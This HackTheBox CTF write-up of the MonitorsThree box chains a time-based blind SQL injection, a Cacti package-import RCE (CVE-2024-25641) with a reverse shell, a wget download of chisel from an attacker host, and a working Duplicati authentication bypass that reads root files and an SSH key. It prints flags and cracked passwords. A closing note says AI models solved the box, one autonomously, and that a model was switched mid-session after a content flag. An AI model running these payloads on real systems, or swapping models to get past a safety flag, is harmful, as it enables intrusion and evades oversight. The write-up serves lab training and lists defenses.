---
tags:
  - CTF
  - HackTheBox
  - writeup
  - sqli
  - time-based-blind
  - sqlmap
  - cacti
  - cve-2024-25641
  - rce
  - md5
  - bcrypt
  - duplicati
  - auth-bypass
  - docker
  - linux-privesc
  - backup-abuse
  - vhost-discovery
  - ssh-key-extraction
difficulty: Medium
platform: HackTheBox
date: 2026-05-13
status: Pwned ✅
flags:
  user: 54589284ed6051dd41f995a476788093
  root: 509dfed8a14e1eee7bba9d1ab99b33c2
---

# MonitorsThree — HackTheBox

---

## Summary

MonitorsThree is a medium-difficulty Linux box featuring a PHP/nginx company website with a forgot-password endpoint vulnerable to time-based blind SQL injection. Exploitation yields `admin:greencacti2001`, which authenticates to a Cacti 1.2.26 subdomain vulnerable to CVE-2024-25641 (authenticated arbitrary file write via package import), producing a foothold as `www-data`. Cacti's MySQL config exposes `cactiuser:cactiuser`; querying the `user_auth` table yields `marcus`'s bcrypt hash, which cracks to `12345678910`. SSH requires key-based auth, so privilege escalation runs through Duplicati 2.0.8.1 on localhost:8200. The Duplicati SQLite config is world-readable and contains the server-passphrase used directly in the challenge-response, enabling authentication without knowing the actual password. Duplicati runs as root in a Docker container with the host filesystem mounted at `/source/`, making it an arbitrary root file-read primitive via backup jobs. Backing up `/source/root/` yields the root flag; backing up `/source/home/marcus/` yields the user flag and marcus's SSH private key.

---

## Flags

| Flag | Value |
|---|---|
| User flag | `54589284ed6051dd41f995a476788093` |
| Root flag | `509dfed8a14e1eee7bba9d1ab99b33c2` |

---

## Enumeration

```bash
mkdir -p ~/ctf/monitorsthree && cd ~/ctf/monitorsthree
echo "10.129.231.115 monitorsthree.htb" | sudo tee -a /etc/hosts

sudo nmap -sCV -T4 --open -oN nmap-initial.txt monitorsthree.htb
# 22/tcp open  ssh   OpenSSH 8.9p1 Ubuntu 3ubuntu0.10
# 80/tcp open  http  nginx 1.18.0 (Ubuntu)
# Port 8200 filtered externally — Duplicati is localhost-only

sudo nmap -p- -T4 --min-rate 2000 --open -oN nmap-allports.txt monitorsthree.htb
# Same: 22 + 80 only externally visible
```

Web recon finds `/login.php` and `/forgot_password.php` on the main site. `/admin/` exists but returns 403.

Vhost discovery:

```bash
ffuf -u http://monitorsthree.htb/ \
  -H "Host: FUZZ.monitorsthree.htb" \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt \
  -t 50 -fs 13560
# cacti    [Status: 302, Size: 0]

sudo sed -i 's/monitorsthree.htb/monitorsthree.htb cacti.monitorsthree.htb/' /etc/hosts
curl -sL http://cacti.monitorsthree.htb/cacti/ | grep -i version
# Version 1.2.26
```

> [!tip] **Filter ffuf by Baseline Size**
> All subdomains return the same default vhost response. Run ffuf once to identify the baseline size (13560 bytes here), then rerun with `-fs 13560`. Anything that survives is a real vhost.

---

## Step 1 — Time-Based Blind SQLi on `/forgot_password.php`

The forgot-password form passes `username` to a SQL query without sanitization. The response body is always empty (302 redirect), so the only side channel is timing.

```bash
URL="http://monitorsthree.htb/forgot_password.php"

# Baseline: ~0.13s
time curl -s -X POST "$URL" --data-urlencode "username=admin" -o /dev/null

# Injection confirmed: ~5s delay
time curl -s -X POST "$URL" --data-urlencode "username=admin' AND SLEEP(5)-- -" -o /dev/null

# OR variant reveals row count: 20s ÷ 5s = ~4 rows
time curl -s -X POST "$URL" --data-urlencode "username=x' OR SLEEP(5)-- -" -o /dev/null
```

sqlmap extraction (skip full schema enumeration — go straight to the target):

```bash
sqlmap -u "http://monitorsthree.htb/forgot_password.php" \
  --data="username=admin" \
  --technique=T --batch --threads=5 --dbms=mysql \
  -D monitorsthree_db -T users -C username,password --dump
```

```
admin     | 31a181c8372e3afc59dab863430610e8  (MD5)
janderson | 1e68b6eb86b45f6d92f8f292428f77ac  (MD5, NOT in rockyou)
```

```bash
# admin MD5 — mode 0, cracks in seconds
hashcat -m 0 admin_hash.txt rockyou.txt
# 31a181c8372e3afc59dab863430610e8:greencacti2001
```

> [!warning] **Time-Based SQLi on High-Latency Networks**
> sqlmap's statistical baseline can take 10-20+ minutes on noisy VPN connections. If the network RTT is >1s, increase `--time-sec` to create a larger signal gap (e.g., `--time-sec=10`). For a hand-rolled binary search extractor, use a SLEEP value at least 3x the baseline RTT and implement per-character retry logic — timing errors corrupt characters and may require surgical re-extraction of specific positions by comparing two partial extractions.

> [!note] **Skip Full Schema Enumeration on Time-Based Injection**
> `--columns` against a 9-column table at 3-5s/char takes 60+ minutes. Guess common column names and go straight to `-C username,password --dump`. If the column doesn't exist, sqlmap errors immediately — cheap miss, saves time.

---

## Step 2 — CVE-2024-25641: Cacti RCE via Package Import

CVE-2024-25641 affects Cacti < 1.2.27. The `import_package()` function trusts filenames and content from uploaded `.xml.gz` archives, writing arbitrary PHP to the Cacti base path.

```bash
git clone https://github.com/D3Ext/CVE-2024-25641 cacti-poc
cd cacti-poc && pip install -r requirements.txt --break-system-packages

rlwrap nc -lnvp 4444

python3 exploit.py \
  --url http://cacti.monitorsthree.htb/cacti/ \
  --user admin --password 'greencacti2001' \
  --lhost <ATTACKER_IP> --lport 4444
```

> [!important] **Persist Before the Cron Kills Your Shell**
> A cleanup script purges non-whitelisted files from `/var/www/html/cacti/resource/` every few minutes. Move or copy the webshell to `/var/www/html/cacti/cache/` immediately — that directory is outside the cleanup scope. Find cleanup boundaries with: `find /etc/cron* /var/spool/cron /root -name "*.sh" 2>/dev/null`.

Shell lands as `www-data`. TTY upgrade:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl-Z
stty raw -echo; fg
# Enter
export TERM=xterm
```

---

## Step 3 — Cacti DB Creds → Marcus Hash

```bash
grep -E 'database_(username|password|default)' /var/www/html/cacti/include/config.php
# cactiuser : cactiuser

mysql -ucactiuser -pcactiuser cacti \
  -e "SELECT username,password,full_name FROM user_auth;" 2>&1
```

```
admin  | $2y$10$tjPSsSP6UovL3OTNeam4Oe24TSRuSRRApmqf5vPinSer3mDuyG90G | Administrator
marcus | $2y$10$Fq8wGXvlM3Le.5LIzmM9weFs9s6W2i1FLg3yrdNGmkIaxo79IBjtK | Marcus
```

```bash
# bcrypt — mode 3200. 12345678910 is early in rockyou (~position 1408).
hashcat -m 3200 marcus_hash.txt rockyou.txt
# cracked: 12345678910
```

SSH attempt fails — key auth only. Port enumeration:

```bash
ss -tlnp
# 127.0.0.1:8200  → Duplicati (Server: Tiny WebServer, xsrf-token cookie)
# 0.0.0.0:8084    → mono/xsp4 (NOT Duplicati — different app)
```

> [!warning] **Port 8084 Is Not Duplicati**
> The mono process on 8084 runs xsp4 (ASP.NET dev server). Verify by curling: 8084 times out, 8200 returns an HTTP redirect to `/login.html` with `xsrf-token` cookie and `Server: Tiny WebServer`.

---

## Step 4 — Duplicati Auth Bypass

The Duplicati SQLite config is world-readable:

```bash
ls -la /opt/duplicati/config/
# -rw-r--r-- 1 root root 90112 Duplicati-server.sqlite

python3 -c "
import sqlite3
conn = sqlite3.connect('/opt/duplicati/config/Duplicati-server.sqlite')
for row in conn.execute(\"SELECT name, value FROM Option WHERE name LIKE '%passphrase%'\"):
    print(row)
"
# ('server-passphrase', 'Wb6e855L3sN9LTaCuwPXuautswTIQbekmMAr7BrK2Ho=')
# ('server-passphrase-salt', 'xTfykWV1dATpFZvPhClEJLJzYA5A4L74hX7FK8XmY0I=')
```

Set up chisel tunnel:

```bash
# Kali
chisel server --reverse -p 9999

# Target
wget http://<ATTACKER_IP>:8888/chisel -O /tmp/chisel && chmod +x /tmp/chisel
/tmp/chisel client <ATTACKER_IP>:9999 R:8200:127.0.0.1:8200 &
```

Auth bypass (GitHub issue #5197 — server-passphrase accepted as authentication token):

```python
import requests, hashlib, base64, urllib.parse, json

BASE = "http://localhost:8200"
SERVER_PASSPHRASE_B64 = "Wb6e855L3sN9LTaCuwPXuautswTIQbekmMAr7BrK2Ho="

def pj(r):
    return json.loads(r.content.decode("utf-8-sig"))  # handle UTF-8 BOM

s = requests.Session()
r = s.post(f"{BASE}/login.cgi", data={"get-nonce": "1"})
nonce_b64 = pj(r)["Nonce"]  # use body, not URL-encoded cookie

nonce_bytes = base64.b64decode(nonce_b64)
passphrase_bytes = base64.b64decode(SERVER_PASSPHRASE_B64)
noncedpwd = base64.b64encode(hashlib.sha256(nonce_bytes + passphrase_bytes).digest()).decode()

r = s.post(f"{BASE}/login.cgi", data={"password": noncedpwd})
print(pj(r))  # {"Status": "OK"}

xsrf = urllib.parse.unquote(s.cookies["xsrf-token"])  # must URL-decode
```

> [!important] **Two Critical Duplicati API Gotchas**
> 1. Responses have a UTF-8 BOM — use `json.loads(r.content.decode("utf-8-sig"))` not `r.json()`.
> 2. The `xsrf-token` cookie is URL-encoded. Apply `urllib.parse.unquote()` before using as `X-XSRF-Token` header, or API calls return 400.

> [!note] **Alternative: Hardcoded Password in Root's Python Script**
> [UNSURE ABOUT THIS] Root's home contains a Duplicati CLI Python script with `password = "MonitorsThreeDuplicatiBackupPassword2024"` hardcoded. This is likely the intended path, but it's only readable after achieving root — a circular dependency unless extracted via the Duplicati backup primitive first.

---

## Step 5 — Duplicati Backup Abuse → Flags

Duplicati runs as root in Docker with host `/` mounted at `/source/`. Backup jobs using `/source/` paths operate directly on host files. This is equivalent to root file-read on the host.

Path mapping confirmed from existing Cacti backup:
- `Sources: ["/source/var/www/html/cacti/"]` → host `/var/www/html/cacti/` ✓
- `TargetURL: "file:///source/opt/backups/cacti/"` → host `/opt/backups/cacti/` ✓

```python
def api(method, path, **kw):
    h = kw.pop("headers", {}); h["X-XSRF-Token"] = xsrf
    return s.request(method, f"{BASE}{path}", headers=h, **kw)

def backup(name, source, target):
    cfg = {
        "Backup": {
            "Name": name, "Tags": [],
            "TargetURL": f"file:///source{target}",
            "Sources": [f"/source{source}"],
            "Settings": [
                {"Filter":"","Name":"encryption-module","Value":"","Argument":None},
                {"Filter":"","Name":"compression-module","Value":"zip","Argument":None},
                {"Filter":"","Name":"dblock-size","Value":"50mb","Argument":None},
                {"Filter":"","Name":"--no-encryption","Value":"true","Argument":None}
            ],
            "Filters":[], "Metadata":{}, "IsTemporary":False
        },
        "Schedule": None
    }
    r = api("POST", "/api/v1/backups", json=cfg)
    bid = pj(r)["ID"]
    api("POST", f"/api/v1/backup/{bid}/run")
    return bid

import time

# Root flag
backup("RootDump", "/root/", "/opt/backups/root_dump/")
time.sleep(10)
# Files appear at /opt/backups/root_dump/ (readable by www-data)
```

Extract from dblock (unencrypted content-addressed chunks):

```bash
cd /tmp && mkdir root_extract && cd root_extract
cp /opt/backups/root_dump/*.dblock.zip .
mkdir chunks && cd chunks && unzip -q ../*.dblock.zip

# Root flag = 33 bytes (32 hex + newline)
find . -size 33c -exec cat {} \;
# 509dfed8a14e1eee7bba9d1ab99b33c2
```

User flag + SSH key (write to web-accessible directory to download directly):

```python
# Target the Cacti cache dir — downloadable via HTTP without shell read
backup("MarcusDump", "/home/marcus/", "/var/www/html/cacti/cache/mb/")
```

```bash
# Download from Kali directly
curl -o marcus_dblock.zip \
  "http://cacti.monitorsthree.htb/cacti/cache/mb/duplicati-b*.dblock.zip"

mkdir marcus_extract && cd marcus_extract
unzip -q ../marcus_dblock.zip

# User flag
find . -size 33c -exec cat {} \;
# 54589284ed6051dd41f995a476788093

# SSH private key
grep -rl "BEGIN OPENSSH PRIVATE KEY" . | xargs cat > marcus_id_rsa
chmod 600 marcus_id_rsa
ssh -i marcus_id_rsa marcus@monitorsthree.htb "cat ~/user.txt"
```

> [!tip] **Write Backups to Web-Accessible Directories**
> Targeting the Duplicati backup destination at a web-served path (e.g., `/var/www/html/cacti/cache/mb/`) lets you download dblocks directly via HTTP from your attack box — no additional shell access or file transfer required.

---

## Attack Chain Summary

```
Port 80 — monitorsthree.htb
  → /forgot_password.php — time-based blind SQLi (MariaDB, single-quote)
  → sqlmap: admin MD5 → hashcat mode 0 → admin:greencacti2001
  → janderson MD5: uncrackable (not in rockyou + 430B rule candidates)

Vhost: cacti.monitorsthree.htb → Cacti 1.2.26
  → CVE-2024-25641: authenticated package import RCE → www-data
  → Webshell persisted to /cacti/cache/ (avoids cleanup cron on /resource/)

www-data → config.php → cactiuser:cactiuser → MySQL
  → user_auth: marcus bcrypt → hashcat mode 3200 → 12345678910
  → SSH: Permission denied (publickey)

ss -tlnp → 127.0.0.1:8200 (Duplicati 2.0.8.1)
  → /opt/duplicati/config/Duplicati-server.sqlite (world-readable, 0644)
  → server-passphrase extracted → auth bypass (GitHub issue #5197)
  → chisel tunnel: localhost:8200 → Kali

Duplicati: root in Docker, host / mounted as /source/
  → Backup /source/root/ → /opt/backups/root_dump/ → root flag ✓
  → Backup /source/home/marcus/ → /cacti/cache/mb/ → HTTP download
  → dblock: user flag + SSH private key → SSH as marcus confirmed ✓
```

---

## Key Concepts

**Time-Based Blind SQL Injection With Empty Responses**

When an application returns identical HTTP responses regardless of query results, timing is the only available side channel. `IF(condition, SLEEP(N), 0)` leaks one bit per probe. Binary search over a 94-character ASCII range identifies each character in ~7 probes. The OR variant (`username=x' OR SLEEP(N)-- -`) fires once per matching row and reveals row count from total delay. Network jitter is the primary challenge: maintain a signal gap of at least 3x the baseline RTT.

**CVE-2024-25641 — Cacti Package Import RCE**

The `import_package()` function in Cacti < 1.2.27 trusts filenames and content from uploaded `.xml.gz` archives. The two-step import flow (preview → confirm) is required: the preview response contains a `file_id` checkbox that must be resubmitted to confirm the file write. Files land in `/resource/` which cleanup crons may purge; `cache/` is outside the cleanup scope.

**Duplicati Server-Passphrase Authentication Bypass**

Duplicati's challenge-response login computes `noncedpwd = base64(SHA256(nonce + saltedpwd))`. The server accepts the stored `server-passphrase` as a valid `saltedpwd` without knowing the actual password. The `Duplicati-server.sqlite` is often left mode 0644, making any local user capable of authenticating to the Duplicati API.

**Docker Host Filesystem as Root File-Read Primitive**

When a Docker container runs as root with the host filesystem bind-mounted (host `/` → container `/source/`), Duplicati backup jobs targeting `/source/[path]` operate on host files with root privileges. This is not a container escape — it operates within the container's intended API — but produces root file-read on the host. Any backup tool running as root in a container with host volume access deserves immediate scrutiny.

**Duplicati dblock Chunk Extraction**

With `--no-encryption`, dblocks are zip archives containing content-addressed chunks named by SHA-256 hash. Small files (flags, SSH keys, dotfiles) typically fit in one chunk. Identify candidates by size (33 bytes = flag) or content pattern (`BEGIN OPENSSH`). No manifest mapping needed for targeted extraction.

---

## Detection / Defense

| Control | What It Prevents |
|---|---|
| Parameterized queries on all user inputs | The SQLi foothold entirely |
| Keep Cacti patched to ≥ 1.2.27 | CVE-2024-25641 arbitrary file write |
| Set `Duplicati-server.sqlite` to mode 600 | Passphrase extraction by non-root users |
| Run Duplicati as a dedicated low-privilege user | Limits what backup jobs can read |
| Use specific Docker volume mounts, not `/:/source` | Eliminates the backup-as-root-read primitive |
| Monitor Duplicati API for new backup job creation | Detects abuse post-compromise |
| Document cleanup cron scope internally only | Slows attackers finding persistence locations |

---

## Dead Ends

| Approach | Why It Failed |
|---|---|
| Cracking janderson's MD5 | Not in rockyou + rockyou-30000 (430B candidates) |
| SSH with `marcus:12345678910` | Server enforces key-only auth |
| Port 8084 as Duplicati | It's mono/xsp4, a different app |
| Duplicati TargetURL `file:///tmp/...` | `/tmp/` inside container ≠ `/tmp/` on host |

---

## Tools

| Tool | Purpose |
|---|---|
| `nmap` | Port scanning, service detection |
| `ffuf` | Vhost discovery |
| `sqlmap` | Time-based blind SQLi extraction |
| `curl` | HTTP probing, webshell interaction |
| `hashcat` | MD5 (mode 0) and bcrypt (mode 3200) cracking |
| `D3Ext/CVE-2024-25641` | Cacti authenticated RCE PoC |
| `nc` / `rlwrap` | Reverse shell listener |
| `chisel` | TCP tunnel for Duplicati access |
| `python3` (requests) | Duplicati API auth bypass + backup management |
| `sqlite3` / Python sqlite3 | Server-passphrase extraction |
| `unzip` | dblock chunk extraction |
| `ssh` | Final access as marcus |

---

## Lessons Learned

1. **Always enumerate localhost services from your foothold before escalating.** Port 8200 was filtered externally but open on loopback. `ss -tlnp` from www-data surfaces services nmap never sees. Run this immediately on every foothold.

2. **Find cleanup cron boundaries before planting persistent shells.** Cacti's cron purged `/resource/` periodically. The `cache/` directory was outside scope — finding this boundary enabled persistent access. Run `find /etc/cron* /var/spool/cron /root -name "*.sh" 2>/dev/null` post-foothold.

3. **World-readable service config databases are critical findings.** The Duplicati SQLite (mode 0644) contained the equivalent of a session secret. `find / -name "*.sqlite" -readable 2>/dev/null` belongs on every post-foothold checklist.

4. **Understand auth flows before assuming you need the password.** Duplicati's stored hash was the credential, not a verifier. Reading `login.js` or the GitHub issue revealed this. When facing locally-running service login pages, look for the config database before cracking.

5. **Backup software running as root is a privilege escalation path.** Any backup tool with root access and an API reachable by lower-privileged users is a root file-read primitive. Duplicati, Bacula, Amanda, and similar tools deserve immediate attention in post-foothold enumeration.

6. **Write backup targets to web-accessible directories to avoid extra file transfer steps.** Targeting `/var/www/html/cacti/cache/mb/` let dblocks be downloaded from Kali via HTTP directly — no additional shell session or scp needed.

7. **On corrupted time-based extraction, identify and re-extract only corrupted positions.** Comparing two partial extractions reveals which character positions differ. Re-querying only those positions (not the full value) recovers the correct data in minutes rather than re-running the full extraction.

---

## Note on Parallel Runs

This box was solved in two independent runs for comparison purposes.

**Run 1 — Collaborative (Larry + Claude Opus/Sonnet, 3h 23m):** SQLi via sqlmap with a long statistical baseline phase (~2h 45m total). Duplicati access via server-passphrase bypass + chisel tunnel. Both flags extracted from dblocks via host shell. SSH access as marcus not achieved (flags obtained without it). Mid-session model switch Opus → Sonnet at ~3h due to content flag.

**Run 2 — Autonomous (Claude Code high-tier, 2h 48m):** SQLi via custom binary-search extractor (faster but network latency caused hash corruption requiring forensic reconstruction of specific positions). Post-foothold used persistent webshell in `cache/` and web-accessible backup targets — more elegant than the reverse-shell approach in Run 1. Marcus's SSH key successfully extracted and used. Network baseline was 3.3s vs 0.13s in Run 1 — a 25x disadvantage that cost ~60-70 minutes on extraction.

Run 2 was 35 minutes faster despite significantly worse network conditions. The primary advantages: webshell-for-enumeration (no TTY complexity), web-accessible backup destination (no extra file transfer), and targeted dblock extraction. The forensic partial-extraction recovery was the standout technical moment of the autonomous run.

---

*HackTheBox — MonitorsThree | Pwned*
